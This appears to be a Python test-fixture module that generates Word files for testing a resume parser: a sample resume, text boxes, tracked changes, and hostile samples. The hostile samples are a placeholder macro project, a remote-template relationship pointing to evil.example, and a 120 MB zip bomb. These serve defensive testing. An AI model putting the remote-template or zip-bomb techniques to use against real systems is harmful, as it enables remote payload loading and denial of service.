"""Word files built for the tests, with the things real resumes contain."""

import io
import zipfile

from docx import Document
from docx.opc.constants import RELATIONSHIP_TYPE
from docx.oxml import parse_xml
from docx.oxml.ns import nsdecls, qn
from docx.shared import Pt, RGBColor

TEXT_BOX = (
    '<w:r {ns} xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" '
    'xmlns:wps="http://schemas.microsoft.com/office/word/2010/wordprocessingShape" '
    'xmlns:v="urn:schemas-microsoft-com:vml">'
    "<mc:AlternateContent>"
    '<mc:Choice Requires="wps"><w:drawing><wps:txbx><w:txbxContent>'
    "<w:p><w:r><w:t>Certified in Box Work</w:t></w:r></w:p>"
    "</w:txbxContent></wps:txbx></w:drawing></mc:Choice>"
    "<mc:Fallback><w:pict><v:textbox><w:txbxContent>"
    "<w:p><w:r><w:t>Certified in Box Work</w:t></w:r></w:p>"
    "</w:txbxContent></v:textbox></w:pict></mc:Fallback>"
    "</mc:AlternateContent></w:r>"
)


def save(document) -> bytes:
    out = io.BytesIO()
    document.save(out)
    return out.getvalue()


def add_link(document, paragraph, label, url):
    rel = document.part.relate_to(url, RELATIONSHIP_TYPE.HYPERLINK, is_external=True)
    link = parse_xml(f'<w:hyperlink {nsdecls("w", "r")} r:id="{rel}"><w:r><w:t>{label}</w:t></w:r></w:hyperlink>')
    paragraph._p.append(link)


def resume_docx() -> bytes:
    """Contact details in the header, bullets with mixed formatting, skills in a table."""
    d = Document()
    d.sections[0].header.paragraphs[0].text = "asha@example.com | +91 98765 43210 | Pune, India"
    d.add_paragraph().add_run("Asha Rao").bold = True
    p = d.add_paragraph()
    p.add_run("Find me on ")
    add_link(d, p, "GitHub", "https://github.com/example")
    d.add_heading("Summary", 1)
    d.add_paragraph("Backend developer with three years of experience in Python services.")
    d.add_heading("Experience", 1)
    p = d.add_paragraph()
    p.add_run("Software Engineer").bold = True
    p.add_run(", Brightpath Systems\tJul 2023 – Present")
    p = d.add_paragraph(style="List Bullet")
    for text, bold in (
        ("Built the order service in ", False),
        ("FastAPI", True),
        (", handling 2M requests a day", False),
    ):
        run = p.add_run(text)
        run.bold = bold or None
        run.font.size = Pt(11)
        run.font.color.rgb = RGBColor(0x33, 0x33, 0x33)
    d.add_paragraph("Worked on database performance", style="List Bullet")
    d.add_paragraph("Organised the team's weekly demo", style="List Bullet")
    d.add_heading("Education", 1)
    d.add_paragraph("B.Tech, Computer Science, Example Institute\t2017 – 2021")
    d.add_heading("Skills", 1)
    table = d.add_table(rows=2, cols=2)
    for row, (name, skills) in enumerate((("Languages", "Python, SQL"), ("Tools", "FastAPI, Docker"))):
        table.cell(row, 0).text, table.cell(row, 1).text = name, skills
    return save(d)


def docx_with_text_box() -> bytes:
    d = Document()
    p = d.add_paragraph("Before the box")
    p._p.append(parse_xml(TEXT_BOX.format(ns=nsdecls("w"))))
    d.add_paragraph("After the box")
    return save(d)


def docx_with_deleted_text() -> bytes:
    d = Document()
    p = d.add_paragraph("Kept")
    p._p.append(
        parse_xml(f'<w:del {nsdecls("w")} w:id="1" w:author="x"><w:r><w:delText> removed</w:delText></w:r></w:del>')
    )
    p._p.append(parse_xml(f'<w:ins {nsdecls("w")} w:id="2" w:author="x"><w:r><w:t> added</w:t></w:r></w:ins>'))
    return save(d)


def rewrite_zip(data: bytes, *, change=None, add=None) -> bytes:
    out = io.BytesIO()
    with (
        zipfile.ZipFile(io.BytesIO(data)) as source,
        zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as target,
    ):
        for item in source.infolist():
            content = source.read(item)
            target.writestr(item.filename, (change or {}).get(item.filename, lambda b: b)(content))
        for name, content in (add or {}).items():
            target.writestr(name, content)
    return out.getvalue()


def docx_with_macros() -> bytes:
    return rewrite_zip(resume_docx(), add={"word/vbaProject.bin": b"macro"})


def docx_with_outside_template() -> bytes:
    rels = (
        b'<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/'
        b'attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>'
    )
    return rewrite_zip(resume_docx(), add={"word/_rels/settings.xml.rels": rels})


def zip_bomb() -> bytes:
    return rewrite_zip(resume_docx(), add={"word/media/big.bin": b"\0" * (120 * 1024 * 1024)})


__all__ = ["qn"]
